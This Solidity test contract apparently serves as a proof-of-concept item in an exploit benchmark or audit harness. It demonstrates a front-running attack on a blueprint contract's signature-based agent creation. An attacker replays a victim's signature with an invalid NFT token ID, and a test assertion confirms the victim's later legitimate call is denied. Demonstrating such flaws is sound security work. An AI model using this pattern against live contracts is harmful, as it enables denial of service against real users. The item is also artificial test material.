// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L11_r1 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    string constant SERVER = "app.crestal.network";

    function _sig(bytes32 projectId, string memory base64) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _callData(bytes32 projectId, string memory base64, bytes memory sig, uint256 tokenId)
        internal
        pure
        returns (bytes memory)
    {
        return abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            projectId,
            base64,
            address(0),
            SERVER,
            sig,
            tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address signer = vm.addr(PK);
        address attacker = address(0xBEEF);
        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);
        nft.mint(signer, 2);

        bytes32 pBefore = keccak256("before");
        string memory bBefore = "before";
        bytes memory dataBefore = _callData(pBefore, bBefore, _sig(pBefore, bBefore), 1);
        vm.prank(signer);
        bool okBefore = _probe("createAgentWithSigWithNFT", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        bytes32 pAttack = keccak256("attack");
        string memory bAttack = "attack";
        bytes memory dataAttack = _callData(pAttack, bAttack, _sig(pAttack, bAttack), 999);
        vm.prank(attacker);
        (bool attackOk,) = address(blueprint).call(dataAttack);
        assertFalse(attackOk, "invalid tokenId should revert");

        bytes32 pAfter = keccak256("after");
        string memory bAfter = "after";
        bytes memory dataAfter = _callData(pAfter, bAfter, _sig(pAfter, bAfter), 2);
        vm.prank(signer);
        bool okAfter = _probe("createAgentWithSigWithNFT", address(blueprint), dataAfter);
        assertFalse(okAfter, "legitimate operation should be DoSed");
    }
}
